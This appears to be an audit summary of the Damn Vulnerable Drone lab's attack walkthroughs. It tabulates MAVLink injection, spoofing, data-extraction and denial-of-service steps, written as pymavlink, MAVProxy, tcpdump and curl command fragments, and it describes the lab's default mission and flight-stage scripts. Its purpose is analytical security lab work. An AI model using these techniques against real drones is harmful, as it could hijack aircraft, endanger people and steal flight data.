# DVD Wiki Attack-Walkthrough Extract (S3-R2, READ-ONLY)

- **Source used:** `git clone https://github.com/nicholasaleks/Damn-Vulnerable-Drone.wiki.git`
  → `/home/user/honeydrone/audit_out/dvd_wiki` (network clone succeeded; fallback NOT needed).
- **Cross-checked source (flight states / mission):** `upstream/Damn-Vulnerable-Drone`
  (GCS stage scripts + shipped mission file) and `dvd/overlay/ground-control-station/stages/`.
- Wiki page URL pattern: `https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/<Page-Name>`.

Connection endpoint used across all pymavlink walkthroughs: `tcp:10.13.0.3:5760`
(FC MAVLink TCP), except RTH-override/Flight-Mode which show `udp:...:14550` (GCS link),
and Companion-Takeover which is HTTP `http://localhost:3000`.

---

## Per-scenario step tables

Third column = "value taken from a PRIOR step's protocol output". If every row is
"— (hardcoded / none)", the scenario is ONE-SHOT. If any row must transcribe a value the
protocol returned earlier, it is COMPOSITION.

### 1. Waypoint Injection  (Injection)
URL: /wiki/Waypoint-Injection
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | `pip install pymavlink` | — | pip |
| 2 | `master.wait_heartbeat()` | — (learns target_system, but self-contained) | pymavlink |
| 3 | `mission_item_send(seq=0, MAV_CMD_NAV_WAYPOINT, lat=-35.363261, lon=149.165230, alt=20)` | — (seq & coords hardcoded; sent UNSOLICITED, no mission_count handshake) | pymavlink |
**ONE-SHOT.** Single forged `MISSION_ITEM`; nothing transcribed from a prior reply.

### 2. Mission Extraction  (Exfiltration)
URL: /wiki/Mission-Extraction
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | `mission_request_list_send()` | — | pymavlink |
| 2 | recv `MISSION_COUNT` → `msg.count` | — (this IS the returned count) | pymavlink |
| 3 | loop recv `MISSION_ITEM_INT`; stop when `len==msg.seq+1` | **`MISSION_COUNT.count` + `MISSION_ITEM_INT.seq`** gate the read loop | pymavlink |
**COMPOSITION.** Mission-download protocol: the returned COUNT and per-item SEQ drive how
many items are read and when the loop ends (the audit's "mission seq" case).

### 3. Return-to-Home Point Override  (Injection)
URL: /wiki/Return-to-Home-Point-Override
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | `pip install pymavlink` | — | pip |
| 2 | `set_home_position_send(lat,lon,alt hardcoded)` | — | pymavlink |
**ONE-SHOT.** Single `SET_HOME_POSITION`, coords hardcoded.

### 4. Geofencing Attack  (DoS)
URL: /wiki/Geofencing-Attack
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | `pip3 install pymavlink scapy` | — | pip |
| 2 | build raw `PARAM_SET` (sys=1,comp=1 HARDCODED; no wait_heartbeat) | — | pymavlink+scapy |
| 3 | `geo-fencing.py 10.13.0.3:5760 disable` → sends `FENCE_ENABLE=0` (or set_radius/set_alt_max/set_action) | — (all values are CLI args / constants) | raw TCP socket |
**ONE-SHOT.** Fire-and-forget `PARAM_SET` packets; no reply consumed.

### 5. GPS Data Injection  (Injection)
URL: /wiki/GPS-Data-Injection
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | `pip3 install pymavlink` | — | pip |
| 2 | `wait_heartbeat()` | — | pymavlink |
| 3 | loop `gps_input_send(gps_id=1, fix_type=3, lat=473566100,... )` | — (all hardcoded, 1 Hz) | pymavlink |
**ONE-SHOT.** Continuous spoof stream of one canned `GPS_INPUT`.

### 6. Parameter Extraction  (Exfiltration)
URL: /wiki/Parameter-Extraction
| step | command | prior-output value | tool |
|--|--|--|--|
| A1 | Wireshark filter `mavlink.message.name=="PARAM_VALUE"` | — (passive) | Wireshark |
| A2 | `param_request_list_send()` → loop print `PARAM_VALUE` | — (streams ALL; no count needed to fetch) | pymavlink |
| A3 | `module load mavftp; get /APM/Parameters.parm` OR `curl http://localhost:3000/download/parameters` | — (fixed path/URL) | MAVProxy mavftp / curl |
**ONE-SHOT.** `PARAM_REQUEST_LIST` triggers a full broadcast dump; unlike mission/log
download, no returned count/id gates a follow-up request. (MAVFTP sub-path is internally
session/offset-composed but the wiki presents it as a single `get`.)

### 7. Flight Log Extraction  (Exfiltration)
URL: /wiki/Flight-Log-Extraction
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | MAVProxy `log list` | — | MAVProxy |
| 2 | MAVProxy `log download <log_index>` | **`<log_index>` from the `log list` output** | MAVProxy |
| 3 | pymavlink `log_request_list_send()` → recv `LOG_ENTRY(id,size,time)` | — (these ARE the returned values) | pymavlink |
| 4 | `download_log(log_id, log_size)`: loop `log_request_data_send(id, ofs, 90)`, recv `LOG_DATA`, advance `ofs` until `bytes>=size` | **`LOG_ENTRY.id` + `LOG_ENTRY.size`** gate the request id and the ofs-loop length; match on `msg.id/msg.ofs` | pymavlink |
| 5 | `bin2csv -o logs_csv log_1.bin` | filename from step 4 | pybinlog |
**COMPOSITION.** Classic log-download protocol: `LOG_ENTRY.id`/`.size` returned first, then
transcribed into `LOG_REQUEST_DATA` (id + rolling offset) — the audit's "LOG_ENTRY id/size" case.

### 8. FTP Eavesdropping  (Exfiltration)
URL: /wiki/FTP-Eavesdropping
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | `tcpdump -i any port 14550 -w mavftp.pcap` | — | tcpdump |
| 2 | Wireshark filter `mavlink.message.name=="FILE_TRANSFER_PROTOCOL"` | — | Wireshark |
| 3 | reconstruct: reorder by `seq_number`/`offset`, write `data[]` | **per-packet `offset`/`seq_number`** from the observed FTP stream | Python |
| 4 | active MAVProxy: `module load mavftp; ls /; cd /APM/LOGS; get 1.BIN` | **`get` target from the `ls` directory listing**; MAVFTP session-id/offset handshake underneath | MAVProxy mavftp |
**COMPOSITION.** MAVFTP is a stateful session (opcode/session-id/offset); reconstruction and
the active `get` both consume prior returned offsets/listing — the audit's "MAVFTP session id/offset" case.

### 9. MAVLink Injection Attack  (Injection)
URL: /wiki/MAVLink-Injection-Attack
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | install MAVProxy | — | pip |
| 2 | `mavproxy.py --master=udp:127.0.0.1:14550 --out=udp:127.0.0.1:14551` | — | MAVProxy |
| 3 | `command_long_send(MAV_CMD_DO_SET_MODE, base=1, custom=4/GUIDED)` sys=1,comp=1 | — (all hardcoded) | pymavlink |
**ONE-SHOT.** Single canned `COMMAND_LONG` (DO_SET_MODE); nothing transcribed.

### 10. Flight Mode Injection  (Injection)
URL: /wiki/Flight-Mode-Injection
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | install MAVProxy | — | pip |
| 2 | `mavproxy.py --master=udp:127.0.0.1:14550` | — | MAVProxy |
| 3 | `mode` (list modes) | — (informational only) | MAVProxy |
| 4 | `mode auto` / `mode rtl` / `mode guided` ... | — (mode name is a constant, not a prior value) | MAVProxy |
**ONE-SHOT.** Interactive `mode <name>` command; the `mode` list is not consumed.

### 11. Companion Computer Takeover  (Injection)
URL: /wiki/Companion-Computer-Takeover
| step | command | prior-output value | tool |
|--|--|--|--|
| 1 | locate companion web UI (recon) | — | browser |
| 2 | `curl -X POST "http://localhost:3000/telemetry/stop-telemetry"` | — (host/path hardcoded) | curl |
**ONE-SHOT.** Single unauthenticated HTTP POST that stops telemetry.

### 12. Denial-of-Takeoff  (DoS)
URL: /wiki/Denial-of-Takeoff
| step | command | prior-output value | tool |
|--|--|--|--|
| A1 | loop `gps_raw_int_send(fix_type=1, sats=0, eph=1000)` | — | pymavlink |
| A2 | loop `sys_status_send(sensors_health=0x0)` | — | pymavlink |
| A3 | `command_ack_send(MAV_CMD_COMPONENT_ARM_DISARM, MAV_RESULT_FAILED)` | — | pymavlink |
**ONE-SHOT.** Each of the 3 approaches is a canned spoof (bad GPS / unhealthy SYS_STATUS /
forged COMMAND_ACK); no prior output.

---

## DEFAULT MISSION SHIPPED?

**YES.** `upstream/Damn-Vulnerable-Drone/ground-control-station/missions/waypoints_circle.txt`
- 60 coordinate rows (`wc -l`=59, last row no trailing newline), format `lat, lon, alt`.
- All altitude = **3 m**, `MAV_CMD_NAV_WAYPOINT`, frame `GLOBAL_RELATIVE_ALT_INT`.
- Geometry: a 20-point circle centered ~`37.241861, -115.796917` (Groom Lake / Area 51),
  radius ~5e-5 deg (~5 m), repeated ~3 laps.
- No `.plan` / QGC-WPL / `.waypoints` file anywhere; this `.txt` is the only shipped mission.
- Overlay `dvd/overlay/ground-control-station/stages/autopilot-flight.py` reads the same file
  via `DVD_MISSION_FILE` default `/opt/gcs/missions/waypoints_circle.txt`.

---

## FIVE FLIGHT STATES — what each actually changes (from source)

Wiki page: /wiki/Basic-Operations. Stage scripts: `ground-control-station/stages/*.py`.

1. **Initial Boot** — no stage script. Simulates power-on of the flight controller; the
   companion computer establishes its MAVLink connection. Safety checks / calibration.
2. **Arm & Takeoff** — `arm-and-takeoff.py`: `waypoint_clear_all_send()` → wait GPS fix
   (fix_type>=3) → set **GUIDED** → wait EKF (`EKF_POS_HORIZ_ABS`) → `arducopter_arm()` →
   `MAV_CMD_NAV_TAKEOFF` to **2.75 m**. (Upstream silently bypassed GPS timeout; overlay
   removes the bypass and makes every wait bounded.)
3. **Autopilot Flight** — `autopilot-flight.py`: **uploads the `waypoints_circle.txt` mission**
   (`waypoint_clear_all_send` → `mission_count_send(len)` → per-`MISSION_REQUEST` send
   `mission_item_int` with `MAV_CMD_NAV_WAYPOINT`, frame `GLOBAL_RELATIVE_ALT_INT`) → on
   `MISSION_ACK==MAV_MISSION_ACCEPTED` → `set_mode_auto()`. **The mission it runs = the
   60-point 3 m circle over Groom Lake.** (Overlay: won't switch to AUTO unless ACK accepted.)
4. **Emergency / Return-To-Land** — `return-to-land.py`: `PARAM_SET RTL_ALT` (275 cm) →
   set mode **RTL** (`COPTER_MODE_RTL`). (Upstream printed a wrong "50 meters"; overlay
   prints honest cm/m and confirms RTL mode.)
5. **Post-Flight Data Processing** — `post-flight-analysis.py` ships **EMPTY** upstream;
   nominally handling of collected telemetry/logs (data-exfil target surface).

Note: Arm&Takeoff and Autopilot-Flight are what create the live mission/waypoints that
Mission-Extraction and Waypoint-Injection read/target. Without an Autopilot-Flight upload,
Mission-Extraction returns an empty/short mission (only the takeoff item, if any).
